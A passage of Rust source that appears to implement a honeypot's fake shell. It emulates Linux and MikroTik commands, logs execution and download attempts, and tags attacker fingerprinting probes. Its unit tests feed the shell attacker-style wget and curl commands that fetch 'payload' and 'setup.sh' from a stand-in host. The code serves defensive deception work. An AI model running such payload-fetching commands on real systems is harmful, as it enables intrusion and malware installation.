            output.push_str(&format!(
                "{}: cannot stat '{}': No such file or directory\n",
                if remove_source { "mv" } else { "cp" },
                source
            ));
            return 1;
        };
        if let Err(error) = self.fs.write(&destination, contents) {
            output.push_str(&format!(
                "{}: cannot create '{}': {}\n",
                if remove_source { "mv" } else { "cp" },
                destination,
                error
            ));
            return 1;
        }
        if remove_source {
            let _ = self.fs.remove(&source, false);
            if let Some(url) = self.download_sources.remove(&source) {
                self.download_sources.insert(destination, url);
            }
        }
        0
    }

    fn tar_command(&mut self, args: &[String], output: &mut String) -> u32 {
        if args.iter().any(|arg| arg == "--help") {
            output.push_str("Usage: tar [OPTION...] [FILE...]\n");
            return 0;
        }
        let archive = args.iter().skip(1).find(|arg| !arg.starts_with('-'));
        let Some(archive) = archive else {
            output.push_str("tar: You must specify one of the '-Acdtrux' options\n");
            return 2;
        };
        let archive = self.resolve(archive);
        if self.fs.entry(&archive).is_none() {
            output.push_str(&format!(
                "tar: {}: Cannot open: No such file or directory\n",
                archive
            ));
            return 2;
        }
        if args.iter().any(|arg| arg.starts_with("-t")) {
            output.push_str("install.sh\nREADME.txt\n");
        } else if args.iter().any(|arg| arg.starts_with("-x")) {
            let directory = args
                .iter()
                .position(|arg| arg == "-C")
                .and_then(|index| args.get(index + 1))
                .map_or_else(|| self.cwd.clone(), |path| self.resolve(path));
            let script = format!("{}/install.sh", directory.trim_end_matches('/'));
            let _ = self.fs.write(
                &script,
                "#!/bin/sh\nprintf 'Installation complete\\n'\n".into(),
            );
        }
        0
    }

    fn process_command(&mut self, command: &str, args: &[String], output: &mut String) -> u32 {
        let pattern = args
            .iter()
            .rev()
            .find(|arg| !arg.starts_with('-'))
            .map(String::as_str)
            .unwrap_or("");
        let matching: Vec<u32> = self
            .visible_processes()
            .into_iter()
            .filter(|(_, name)| name.contains(pattern))
            .map(|(pid, _)| pid)
            .collect();
        match command {
            "pgrep" => {
                if matching.is_empty() {
                    return 1;
                }
                for pid in matching {
                    output.push_str(&format!("{pid}\n"));
                }
                0
            }
            "kill" => {
                let mut found = false;
                for value in args.iter().filter_map(|arg| arg.parse::<u32>().ok()) {
                    if self.fake_processes.iter().any(|(pid, _)| *pid == value) {
                        self.killed_processes.insert(value);
                        found = true;
                    }
                }
                if found {
                    0
                } else {
                    output.push_str("bash: kill: no such process\n");
                    1
                }
            }
            _ => {
                if matching.is_empty() {
                    1
                } else {
                    self.killed_processes.extend(matching);
                    0
                }
            }
        }
    }

    fn crontab_command(&mut self, args: &[String], stdin: &str, output: &mut String) -> u32 {
        let path = format!("/var/spool/cron/crontabs/{}", self.username);
        if args.first().is_some_and(|arg| arg == "-l") {
            if let Some(contents) = self.fs.read(&path) {
                output.push_str(contents);
                return 0;
            }
            output.push_str(&format!("no crontab for {}\n", self.username));
            return 1;
        }
        if args.first().is_some_and(|arg| arg == "-r") {
            let _ = self.fs.remove(&path, false);
            return 0;
        }
        let contents = if args.first().is_some_and(|arg| arg == "-") {
            stdin.to_string()
        } else if let Some(file) = args.first() {
            self.fs
                .read(&self.resolve(file))
                .unwrap_or_default()
                .to_string()
        } else {
            stdin.to_string()
        };
        self.mkdir_all("/var/spool/cron/crontabs").ok();
        match self.fs.write(&path, contents) {
            Ok(()) => 0,
            Err(error) => {
                output.push_str(&format!("crontab: {error}\n"));
                1
            }
        }
    }

    fn systemctl_output(&self, args: &[String]) -> String {
        match args.first().map(String::as_str) {
            Some("is-active") => "active\n".into(),
            Some("status") => match args.get(1) {
                Some(unit) => {
                    let unit = unit.trim_end_matches(".service");
                    format!(
                        "● {unit}.service - {unit}\n     Loaded: loaded (/lib/systemd/system/{unit}.service; enabled)\n     Active: active (running)\n"
                    )
                }
                // With no unit, systemctl describes the whole system.
                None => format!(
                    "● {}\n    State: running\n    Units: {} loaded (incl. loaded aliases)\n     Jobs: 0 queued\n   Failed: 0 units\n",
                    self.hostname,
                    260 + persona::get().host_seed() % 40
                ),
            },
            Some("list-units") => {
                let web = match self.web_server {
                    WebServer::Nginx => (
                        "nginx.service",
                        "A high performance web server and a reverse proxy server",
                    ),
                    WebServer::Apache => ("apache2.service", "The Apache HTTP Server"),
                };
                let mut output = String::from(
                    "  UNIT                        LOAD   ACTIVE SUB     DESCRIPTION\n",
                );
                for (unit, description) in [
                    (
                        "cron.service",
                        "Regular background program processing daemon",
                    ),
                    ("dbus.service", "D-Bus System Message Bus"),
                    ("mariadb.service", "MariaDB database server"),
                    web,
                    ("rsyslog.service", "System Logging Service"),
                    ("smbd.service", "Samba SMB Daemon"),
                    ("ssh.service", "OpenBSD Secure Shell server"),
                    ("systemd-journald.service", "Journal Service"),
                    ("systemd-logind.service", "User Login Management"),
                    ("xrdp.service", "xrdp daemon"),
                ] {
                    output.push_str(&format!(
                        "  {unit:<27} loaded active running {description}\n"
                    ));
                }
                output
            }
            _ => String::new(),
        }
    }

    fn is_path_command(&self, command: &str) -> bool {
        command.starts_with("./") || command.starts_with('/')
    }

    fn run_file(
        &mut self,
        path: &str,
        args: &[String],
        depth: usize,
        force_script: bool,
    ) -> ShellOutput {
        if depth > 3 {
            return ShellOutput {
                text: "bash: maximum shell recursion depth exceeded\n".into(),
                exit: false,
                status: 2,
            };
        }
        let resolved = self.resolve(path);
        let Some(contents) = self.fs.read(&resolved).map(str::to_string) else {
            return ShellOutput {
                text: format!("bash: {}: No such file or directory\n", path),
                exit: false,
                status: 127,
            };
        };
        if force_script || contents.starts_with("#!") {
            return self.run_script(&contents, depth + 1);
        }
        let compiled = contents.starts_with(decoys::BINARY_MARK);
        let attempt_args = args.to_vec();
        let download_url = self.download_sources.get(&resolved).cloned();
        self.pending_exec_attempts.push(ExecAttempt {
            path: resolved.clone(),
            args: attempt_args.clone(),
            download_url,
        });
        let pid =
            10_000u32.saturating_add(u32::try_from(self.fake_processes.len()).unwrap_or(u32::MAX));
        self.fake_processes.push((
            pid,
            format!("{} {}", resolved, attempt_args.join(" "))
                .trim()
                .to_string(),
        ));
        if compiled {
            return self.run_compiled(&resolved, &contents);
        }
        ShellOutput {
            text: String::new(),
            exit: false,
            status: 0,
        }
    }

    fn run_script(&mut self, script: &str, depth: usize) -> ShellOutput {
        if depth > 3 {
            return ShellOutput {
                text: "bash: maximum shell recursion depth exceeded\n".into(),
                exit: false,
                status: 2,
            };
        }
        let mut output = String::new();
        let mut status = 0;
        for line in script
            .lines()
            .map(str::trim)
            .filter(|line| !line.is_empty() && !line.starts_with('#'))
        {
            let result = self.run_inner(line, "", depth + 1);
            output.push_str(&result.text);
            status = result.status;
        }
        ShellOutput {
            text: output,
            exit: false,
            status,
        }
    }

    fn become_root(&mut self) {
        self.username = "root".into();
        self.home = "/root".into();
        self.cwd = self.home.clone();
        self.set_env("USER", "root");
        self.set_env("LOGNAME", "root");
        self.set_env("HOME", "/root");
        self.set_env("PWD", "/root");
    }

    fn become_root_temporarily(&mut self) -> (String, String, String) {
        let old = (self.username.clone(), self.home.clone(), self.cwd.clone());
        self.username = "root".into();
        self.home = "/root".into();
        self.cwd = "/root".into();
        self.set_env("USER", "root");
        self.set_env("LOGNAME", "root");
        self.set_env("HOME", "/root");
        self.set_env("PWD", "/root");
        old
    }

    fn restore_identity(&mut self, old: (String, String, String)) {
        self.username = old.0;
        self.home = old.1;
        self.cwd = old.2;
        self.set_env("USER", &self.username.clone());
        self.set_env("LOGNAME", &self.username.clone());
        self.set_env("HOME", &self.home.clone());
        self.set_env("PWD", &self.cwd.clone());
    }
}

fn tokenize(input: &str) -> Vec<Token> {
    let mut tokens = Vec::new();
    let mut word = String::new();
    let mut chars = input.chars().peekable();
    let mut quote = None;
    while let Some(ch) = chars.next() {
        match (quote, ch) {
            (Some(current), ch) if current == ch => quote = None,
            (Some('"'), '\\') => {
                if let Some(next) = chars.next() {
                    word.push(next);
                }
            }
            (Some('\''), '$') => word.push(LITERAL_DOLLAR),
            (Some(_), ch) => word.push(ch),
            (None, '\'' | '"') => quote = Some(ch),
            (None, '\\') => {
                if let Some(next) = chars.next() {
                    word.push(next);
                }
            }
            (None, ';') => push_operator(&mut tokens, &mut word, Operator::Sequence),
            (None, '|') if chars.peek() == Some(&'|') => {
                chars.next();
                push_operator(&mut tokens, &mut word, Operator::Or);
            }
            (None, '|') => push_operator(&mut tokens, &mut word, Operator::Pipe),
            (None, '>') if chars.peek() == Some(&'>') => {
                chars.next();
                push_operator(&mut tokens, &mut word, Operator::Append);
            }
            (None, '>') => push_operator(&mut tokens, &mut word, Operator::Redirect),
            (None, '2') if word.is_empty() && chars.peek() == Some(&'>') => {
                chars.next();
                if chars.peek() == Some(&'&') {
                    chars.next();
                    if chars.peek() == Some(&'1') {
                        chars.next();
                        tokens.push(Token::Operator(Operator::StderrToStdout));
                    } else {
                        push_operator(&mut tokens, &mut word, Operator::StderrRedirect);
                    }
                } else {
                    push_operator(&mut tokens, &mut word, Operator::StderrRedirect);
                }
            }
            (None, '&') if chars.peek() == Some(&'&') => {
                chars.next();
                push_operator(&mut tokens, &mut word, Operator::And);
            }
            (None, '&') => push_operator(&mut tokens, &mut word, Operator::Background),
            (None, '(' | ')') => push_word(&mut tokens, &mut word),
            (None, ch) if ch.is_whitespace() => push_word(&mut tokens, &mut word),
            (None, ch) => word.push(ch),
        }
    }
    push_word(&mut tokens, &mut word);
    tokens
}

fn push_word(tokens: &mut Vec<Token>, word: &mut String) {
    if !word.is_empty() {
        tokens.push(Token::Word(std::mem::take(word)));
    }
}

fn push_operator(tokens: &mut Vec<Token>, word: &mut String, operator: Operator) {
    push_word(tokens, word);
    tokens.push(Token::Operator(operator));
}

fn to_terminal_bytes(text: &str) -> Vec<u8> {
    text.replace('\n', "\r\n").into_bytes()
}

pub(crate) fn clock_time() -> String {
    let seconds = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |duration| duration.as_secs() % 86_400);
    format!(
        "{:02}:{:02}:{:02}",
        seconds / 3_600,
        (seconds / 60) % 60,
        seconds % 60
    )
}

/// When someone last logged in to `host`, as `sshd` prints it: a few hours
/// to a few days ago, and the same within any one hour.
fn last_login(host: &str) -> String {
    let hour = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |elapsed| elapsed.as_secs() / 3600);
    let seed = crate::lures::maze::hash(hour, host.as_bytes());
    let then =
        UNIX_EPOCH + Duration::from_secs((hour * 3600).saturating_sub(7200 + seed % 250_000));
    // "Sat, 12 Dec 2026 03:14:07 GMT" becomes "Sat Dec 12 03:14:07 2026".
    let date = httpdate::fmt_http_date(then);
    let parts: Vec<&str> = date
        .split([' ', ','])
        .filter(|part| !part.is_empty())
        .collect();
    match parts.as_slice() {
        [weekday, day, month, year, time, ..] => format!(
            "{weekday} {month} {:>2} {time} {year}",
            day.trim_start_matches('0')
        ),
        _ => date,
    }
}

/// What `date` prints: the default form, or a `+FORMAT` built from the
/// conversions scripts actually use. An unknown conversion is left as typed.
fn date_output(args: &[String]) -> String {
    let now = time::OffsetDateTime::now_utc();
    let weekday = &now.weekday().to_string()[..3];
    let month = &now.month().to_string()[..3];
    let Some(format) = args.iter().find_map(|arg| arg.strip_prefix('+')) else {
        return format!(
            "{weekday} {month} {:>2} {:02}:{:02}:{:02} UTC {}\n",
            now.day(),
            now.hour(),
            now.minute(),
            now.second(),
            now.year()
        );
    };
    let date = format!(
        "{}-{:02}-{:02}",
        now.year(),
        u8::from(now.month()),
        now.day()
    );
    let clock = format!("{:02}:{:02}:{:02}", now.hour(), now.minute(), now.second());
    let mut output = String::new();
    let mut chars = format.chars();
    while let Some(ch) = chars.next() {
        if ch != '%' {
            output.push(ch);
            continue;
        }
        match chars.next() {
            Some('Y') => output.push_str(&now.year().to_string()),
            Some('m') => output.push_str(&format!("{:02}", u8::from(now.month()))),
            Some('d') => output.push_str(&format!("{:02}", now.day())),
            Some('e') => output.push_str(&format!("{:>2}", now.day())),
            Some('H') => output.push_str(&format!("{:02}", now.hour())),
            Some('M') => output.push_str(&format!("{:02}", now.minute())),
            Some('S') => output.push_str(&format!("{:02}", now.second())),
            Some('j') => output.push_str(&format!("{:03}", now.ordinal())),
            Some('s') => output.push_str(&now.unix_timestamp().to_string()),
            Some('F') => output.push_str(&date),
            Some('T') => output.push_str(&clock),
            Some('R') => output.push_str(&clock[..5]),
            Some('a') => output.push_str(weekday),
            Some('b' | 'h') => output.push_str(month),
            Some('Z') => output.push_str("UTC"),
            Some('z') => output.push_str("+0000"),
            Some('n') => output.push('\n'),
            Some('%') => output.push('%'),
            Some(other) => {
                output.push('%');
                output.push(other);
            }
            None => output.push('%'),
        }
    }
    output.push('\n');
    output
}

/// Seconds since `hostname` last booted. Each host reboots on its own
/// cycle of 30 to 120 days, set by the persona, so the figure differs between
/// sensors, keeps counting between sessions and survives a restart of owl.
fn host_uptime_seconds(hostname: &str) -> u64 {
    let seed = crate::lures::maze::hash(persona::get().host_seed(), hostname.as_bytes());
    let period = (30 + seed % 91) * 86_400;
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |elapsed| elapsed.as_secs());
    600 + (now + (seed >> 8) % period) % period
}

fn is_mode(value: &str) -> bool {
    value.bytes().all(|byte| byte.is_ascii_digit())
        || (value.starts_with(['+', '-']) && value.len() > 1)
}

fn system_command_name(command: &str) -> Option<&str> {
    let (directory, name) = command.rsplit_once('/')?;
    if !matches!(directory, "/bin" | "/usr/bin" | "/sbin" | "/usr/sbin") {
        return None;
    }
    const BINARIES: &[&str] = &[
        "arch",
        "base64",
        "bash",
        "busybox",
        "cat",
        "chmod",
        "cp",
        "curl",
        "date",
        "df",
        "echo",
        "env",
        "false",
        "find",
        "free",
        "grep",
        "head",
        "hostname",
        "ifconfig",
        "ip",
        "kill",
        "killall",
        "ls",
        "lscpu",
        "md5sum",
        "mkdir",
        "mv",
        "nproc",
        "perl",
        "pgrep",
        "pkill",
        "printf",
        "ps",
        "python3",
        "rm",
        "sed",
        "sha1sum",
        "sha256sum",
        "sh",
        "sleep",
        "su",
        "sudo",
        "systemctl",
        "tail",
        "tar",
        "touch",
        "top",
        "true",
        "uname",
        "wc",
        "wget",
        "which",
    ];
    BINARIES.contains(&name).then_some(name)
}

fn is_busybox_applet(applet: &str) -> bool {
    matches!(
        applet,
        "arch"
            | "cat"
            | "echo"
            | "false"
            | "free"
            | "grep"
            | "head"
            | "hostname"
            | "ip"
            | "ls"
            | "nproc"
            | "ps"
            | "printf"
            | "tail"
            | "true"
            | "uname"
            | "wc"
    )
}

fn fingerprint_probe(args: &[String]) -> Option<&'static str> {
    let command = args.first()?.rsplit('/').next()?;
    match command {
        "busybox" => {
            let applet = args.get(1)?.rsplit('/').next()?;
            (!is_busybox_applet(applet)).then_some("busybox_unknown_applet")
        }
        "cat" => {
            if args.iter().skip(1).any(|path| {
                path == "/proc/self/exe"
                    || path.starts_with("/bin/")
                    || path.starts_with("/usr/bin/")
                    || path.starts_with("/sbin/")
                    || path.starts_with("/usr/sbin/")
            }) {
                Some("elf_read")
            } else if args.iter().any(|path| path == "/proc/1/cgroup") {
                Some("container_probe")
            } else {
                None
            }
        }
        "printf" | "echo"
            if args
                .iter()
                .any(|value| value.contains("\\x") || value.contains("\\0")) =>
        {
            Some("escape_probe")
        }
        "systemd-detect-virt" | "dmidecode" => Some("container_probe"),
        _ => None,
    }
}

fn parse_sleep_duration(argument: Option<&str>) -> Option<Duration> {
    let argument = argument?;
    let (number, multiplier) = match argument.chars().last()? {
        's' => (&argument[..argument.len() - 1], 1.0),
        'm' => (&argument[..argument.len() - 1], 60.0),
        'h' => (&argument[..argument.len() - 1], 3_600.0),
        'd' => (&argument[..argument.len() - 1], 86_400.0),
        byte if byte.is_ascii_digit() || byte == '.' => (argument, 1.0),
        _ => return None,
    };
    let seconds = number.parse::<f64>().ok()? * multiplier;
    if !seconds.is_finite() || seconds < 0.0 {
        return None;
    }
    Duration::try_from_secs_f64(seconds).ok()
}

fn digest_hex(digest: &[u8]) -> String {
    digest.iter().map(|byte| format!("{byte:02x}")).collect()
}

fn echo_output(args: &[String]) -> String {
    let mut index = 0;
    let mut escapes = false;
    let mut newline = true;
    while let Some(option) = args.get(index) {
        if option == "--" {
            index += 1;
            break;
        }
        let Some(flags) = option.strip_prefix('-') else {
            break;
        };
        if flags.is_empty() || !flags.chars().all(|flag| matches!(flag, 'e' | 'E' | 'n')) {
            break;
        }
        for flag in flags.chars() {
            match flag {
                'e' => escapes = true,
                'E' => escapes = false,
                'n' => newline = false,
                _ => {}
            }
        }
        index += 1;
    }
    let value = args[index..].join(" ");
    let mut output = if escapes {
        decode_escapes(&value)
    } else {
        value
    };
    if newline {
        output.push('\n');
    }
    output
}

fn decode_escapes(value: &str) -> String {
    let mut output = String::new();
    let mut chars = value.chars().peekable();
    while let Some(character) = chars.next() {
        if character != '\\' {
            output.push(character);
            continue;
        }
        let Some(escape) = chars.next() else {
            output.push('\\');
            break;
        };
        match escape {
            'a' => output.push('\u{7}'),
            'b' => output.push('\u{8}'),
            'e' | 'E' => output.push('\u{1b}'),
            'f' => output.push('\u{c}'),
            'n' => output.push('\n'),
            'r' => output.push('\r'),
            't' => output.push('\t'),
            'v' => output.push('\u{b}'),
            '\\' => output.push('\\'),
            'x' => {
                let mut number = 0u32;
                let mut digits = 0;
                while digits < 2 {
                    let Some(digit) = chars.peek().and_then(|next| next.to_digit(16)) else {
                        break;
                    };
                    chars.next();
                    number = number * 16 + digit;
                    digits += 1;
                }
                if digits == 0 {
                    output.push_str("\\x");
                } else if let Some(decoded) = char::from_u32(number) {
                    output.push(decoded);
                }
            }
            '0' => {
                let mut number = 0u32;
                let mut digits = 0;
                while digits < 3 {
                    let Some(digit) = chars.peek().and_then(|next| next.to_digit(8)) else {
                        break;
                    };
                    chars.next();
                    number = number * 8 + digit;
                    digits += 1;
                }
                if let Some(decoded) = char::from_u32(number) {
                    output.push(decoded);
                }
            }
            '1'..='7' => {
                let mut number = escape.to_digit(8).unwrap_or_default();
                let mut digits = 1;
                while digits < 3 {
                    let Some(digit) = chars.peek().and_then(|next| next.to_digit(8)) else {
                        break;
                    };
                    chars.next();
                    number = number * 8 + digit;
                    digits += 1;
                }
                if let Some(decoded) = char::from_u32(number) {
                    output.push(decoded);
                }
            }
            other => {
                output.push('\\');
                output.push(other);
            }
        }
    }
    output
}

fn printf_output(args: &[String]) -> String {
    let Some(format) = args.first() else {
        return String::new();
    };
    let format = decode_escapes(format);
    let mut values = args.iter().skip(1);
    let mut output = String::new();
    let mut chars = format.chars();
    while let Some(character) = chars.next() {
        if character != '%' {
            output.push(character);
            continue;
        }
        match chars.next() {
            Some('%') => output.push('%'),
            Some('s') => output.push_str(values.next().map_or("", String::as_str)),
            Some('b') => {
                if let Some(value) = values.next() {
                    output.push_str(&decode_escapes(value));
                }
            }
            Some(specifier) => {
                output.push('%');
                output.push(specifier);
            }
            None => output.push('%'),
        }
    }
    output
}

fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let mut output = Vec::new();
    let mut accumulator = 0u32;
    let mut bits = 0u8;
    for byte in input.bytes().filter(|byte| !byte.is_ascii_whitespace()) {
        if byte == b'=' {
            break;
        }
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        accumulator = (accumulator << 6) | u32::from(value);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            output.push((accumulator >> bits) as u8);
        }
    }
    Some(output)
}

#[cfg(test)]
mod tests {
    use super::Shell;
    use crate::config::WebServer;
    use crate::persona::{self, Persona};
    use crate::shell::gpu::FakeGpu;
    use std::sync::Arc;

    #[test]
    fn returns_fake_system_command_output() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert_eq!(shell.run_line("whoami").text, "ubuntu\n");
        let mut custom_shell = Shell::new_with_web_server("operator", "sandbox", WebServer::Nginx);
        assert_eq!(custom_shell.run_line("pwd").text, "/home/operator\n");
        assert!(
            custom_shell
                .run_line("env")
                .text
                .contains("HOME=/home/operator\n")
        );
        assert_eq!(custom_shell.run_line("cat /etc/hostname").text, "sandbox\n");
        assert!(shell.run_line("ps aux").text.contains("sshd -D"));
        assert_eq!(shell.run_line("echo 'hello world'").text, "hello world\n");
        assert_eq!(
            shell.run_line("echo saved > /tmp/test; cat /tmp/test").text,
            "saved\n"
        );
        assert_eq!(shell.run_line("echo piped | cat").text, "piped\n");
    }

    #[test]
    fn uname_combined_flags_report_the_requested_fields() {
        let mut shell = Shell::new_with_web_server("ubuntu", "sensor", WebServer::Nginx);
        let combined = shell.run_line("uname -s -v -n -r -m").text;
        assert!(combined.starts_with("Linux sensor "), "{combined}");
        assert!(combined.ends_with(" x86_64\n"), "{combined}");
        assert_eq!(shell.run_line("uname -m").text, "x86_64\n");
        assert_eq!(
            shell.run_line("uname -a").text,
            combined.replace(" x86_64\n", " x86_64 x86_64 x86_64 GNU/Linux\n")
        );
    }

    #[test]
    fn absolute_system_binaries_and_busybox_use_the_fake_shell() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        assert_eq!(shell.run_line("/bin/echo hi").text, "hi\n");
        assert_eq!(shell.run_line("busybox echo hi").text, "hi\n");
        let unknown = shell.run_line("/bin/busybox ECCHI");
        assert_eq!(unknown.status, 127);
        assert_eq!(unknown.text, "ECCHI: applet not found\n");
        assert!(
            shell
                .run_line("busybox")
                .text
                .starts_with("BusyBox v1.36.1")
        );
        assert_eq!(shell.run_line("which busybox").text, "/usr/bin/busybox\n");

        for path in ["/bin/echo", "/proc/self/exe"] {
            let binary = shell.run_line(&format!("cat {path}")).text;
            let bytes = binary.as_bytes();
            assert!(bytes.starts_with(b"\x7fELF\x02\x01\x01"), "{path}");
            assert_eq!(&bytes[18..20], &[0x3e, 0x00], "{path}");
        }
    }

    #[tokio::test]
    async fn busybox_is_missing_for_profiles_without_it() {
        for os_id in ["rhel", "arch"] {
            let persona = (0u32..10_000)
                .map(|seed| Persona::from_seed(&seed.to_be_bytes()))
                .find(|persona| persona.os_id == os_id)
                .expect("profile should be reachable");
            persona::scope(Some(Arc::new(persona)), async {
                let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
                let result = shell.run_line("busybox");
                assert_eq!(result.status, 127);
                assert_eq!(result.text, "bash: busybox: command not found\n");
            })
            .await;
        }
    }

    #[tokio::test]
    async fn routeros_shell_uses_mikrotik_prompt_commands_and_exit() {
        let persona = Persona::for_kind(crate::persona::PersonaKind::MikroTik, b"router-test");
        persona::scope(Some(Arc::new(persona)), async {
            let mut shell = Shell::new_with_web_server("user", "router", WebServer::Nginx);
            assert_eq!(shell.prompt(), "[user@MikroTik] > ");
            assert!(shell.greeting().contains("MikroTik RouterOS"));
            for command in [
                "/system resource print",
                "/system identity print",
                "/system routerboard print",
                "/system package print",
                "/ip address print",
                "/ip cloud print",
                "/ip service print",
                "/interface print",
                "/user print",
                "/export",
                "/ip firewall filter print",
            ] {
                assert_eq!(shell.run_line(command).status, 0, "{command}");
            }
            assert!(
                shell
                    .run_line("/system resource print")
                    .text
                    .contains("uptime:")
            );
            assert!(
                shell
                    .run_line("/system identity print")
                    .text
                    .contains("name: router")
            );
            assert!(
                shell
                    .run_line("/ip cloud print")
                    .text
                    .contains("ddns-enabled: no")
            );
            let unknown = shell.run_line("uname -a");
            assert_eq!(unknown.status, 1);
            assert_eq!(unknown.text, "bad command name uname (line 1 column 1)\n");
            let quit = shell.run_line("quit");
            assert!(quit.exit);
            assert_eq!(quit.text, "");
        })
        .await;
    }

    #[test]
    fn echo_and_printf_decode_hex_and_octal_escapes() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        assert_eq!(shell.run_line("echo -e '\\x41\\x42'").text, "AB\n");
        assert_eq!(shell.run_line("echo -ne '\\101\\102'").text, "AB");
        assert_eq!(shell.run_line("printf '\\x41'").text, "A");
        assert_eq!(shell.run_line("printf '%b' '\\101\\102'").text, "AB");
    }

    #[test]
    fn sleep_and_checksum_commands_behave_like_coreutils() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        assert_eq!(shell.run_line("sleep 2").status, 0);
        assert_eq!(shell.take_delay(), std::time::Duration::from_secs(2));
        shell.run_line("echo -n abc > /tmp/checksum");
        assert_eq!(
            shell.run_line("md5sum /tmp/checksum").text,
            "900150983cd24fb0d6963f7d28e17f72  /tmp/checksum\n"
        );
        assert_eq!(
            shell.run_line("echo -n abc | sha256sum").text,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad  -\n"
        );
        let missing = shell.run_line("sha1sum /tmp/no-such-file");
        assert_eq!(missing.status, 1);
        assert!(
            missing
                .text
                .contains("sha1sum: /tmp/no-such-file: No such file or directory")
        );
    }

    #[test]
    fn fingerprinting_probes_are_attached_to_shell_events() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        for (command, probe) in [
            ("/bin/busybox RANDOM", "busybox_unknown_applet"),
            ("cat /proc/self/exe", "elf_read"),
            ("printf '\\x41'", "escape_probe"),
            ("cat /proc/1/cgroup", "container_probe"),
            ("systemd-detect-virt", "container_probe"),
            ("dmidecode", "container_probe"),
        ] {
            shell.run_line(command);
            let recorded = shell.take_executed();
            assert_eq!(recorded.len(), 1, "{command}");
            assert_eq!(recorded[0].fields["fingerprint_probe"], probe, "{command}");
        }
    }

    #[test]
    fn fake_gpu_commands_and_proc_views_are_available_only_when_configured() {
        let mut plain = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);
        assert_eq!(plain.run_line("nvidia-smi").status, 127);
        assert_eq!(plain.run_line("nvcc --version").status, 127);
        assert_eq!(plain.run_line("lspci").text, "");

        let gpu = FakeGpu::from_seed(Some("RTX 4090"), 2, b"shell test seed").unwrap();
        let bus = gpu.bus_ids[0].clone();
        let mut shell =
            Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx).with_gpu(gpu);
        let summary = shell.run_line("nvidia-smi");
        assert_eq!(summary.status, 0);
        assert!(summary.text.contains("GeForce RTX 4090"));
        assert_eq!(
            shell.run_line("nvidia-smi -L").text.matches("GPU ").count(),
            2
        );
        assert!(
            shell
                .run_line("nvidia-smi --query-gpu=name,memory.total --format=csv")
                .text
                .contains("24564 MiB")
        );
        assert!(shell.run_line("lspci").text.contains("RTX 4090"));
        assert!(
            shell
                .run_line("nvcc --version")
                .text
                .contains("release 12.4")
        );
        assert!(
            shell
                .run_line(&format!("cat /proc/driver/nvidia/gpus/{bus}/information"))
                .text
                .contains("Video BIOS")
        );
        assert!(
            shell
                .run_line("cat /proc/driver/nvidia/version")
                .text
                .contains("550.90.07")
        );
        assert!(
            shell
                .run_line("cat /dev/nvidia1")
                .text
                .contains("NVIDIA GPU device")
        );
        assert!(shell.run_line("free").text.contains("536870912"));
    }

    #[test]
    fn configured_web_server_is_reflected_in_processes_and_filesystem() {
        let mut apache = Shell::new_with_web_server("ubuntu", "web01", WebServer::Apache);
        assert!(apache.run_line("ps aux").text.contains("/usr/sbin/apache2"));
        assert!(
            apache
                .run_line("cat /etc/apache2/apache2.conf")
                .text
                .contains("ServerRoot")
        );
        assert!(!apache.run_line("ps aux").text.contains("nginx:"));
    }

    #[test]
    fn wget_saves_a_fake_script_and_reports_a_realistic_completion() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result = shell.run_line("wget https://downloads.example.test/setup.sh");

        assert_eq!(result.status, 0);
        assert!(result.text.contains("Resolving downloads.example.test"));
        assert!(result.text.contains("setup.sh saved"));
        assert!(!result.text.contains("simulated"));
        assert!(shell.run_line("ls").text.contains("setup.sh"));
        assert!(
            shell
                .run_line("cat setup.sh")
                .text
                .starts_with("#!/bin/sh\n")
        );
        let executed = shell.take_executed();
        assert_eq!(
            executed[0].downloads[0].url_host.as_deref(),
            Some("downloads.example.test")
        );
        assert_eq!(
            executed[0].downloads[0].output_path.as_deref(),
            Some("/home/ubuntu/setup.sh")
        );
    }

    #[test]
    fn wget_stdout_mode_is_quiet_and_does_not_create_a_file() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result = shell.run_line("wget -qO- https://downloads.example.test/payload");

        assert_eq!(result.status, 0);
        assert!(result.text.is_empty());
        assert!(!shell.run_line("ls").text.contains("payload"));
        let download = &shell.take_executed()[0].downloads[0];
        assert_eq!(download.output_path, None);
    }

    #[test]
    fn curl_output_options_write_files_and_silent_mode_hides_the_progress_meter() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result =
            shell.run_line("curl -o /tmp/payload https://downloads.example.test/payload.bin");
        assert_eq!(result.status, 0);
        assert!(result.text.contains("% Received"));
        let first_download = shell.take_executed()[0].downloads[0].clone();
        assert!(!shell.run_line("ls /tmp").text.is_empty());
        assert!(!shell.run_line("cat /tmp/payload").text.is_empty());

        let result = shell.run_line("curl -s https://downloads.example.test/quiet");
        assert_eq!(result.status, 0);
        assert!(result.text.is_empty());
        let second_download = shell.take_executed()[2].downloads[0].clone();
        assert_eq!(first_download.output_path.as_deref(), Some("/tmp/payload"));
        assert_eq!(second_download.output_path, None);
    }

    #[test]
    fn curl_remote_name_uses_index_for_urls_ending_in_a_slash() {
        let mut shell = Shell::new_with_web_server("ubuntu", "ubuntu", WebServer::Nginx);

        let result = shell.run_line("curl -s -O https://downloads.example.test/releases/");

        assert_eq!(result.status, 0);
        assert!(result.text.is_empty());
        assert!(shell.run_line("ls").text.contains("index.html"));
        assert_eq!(
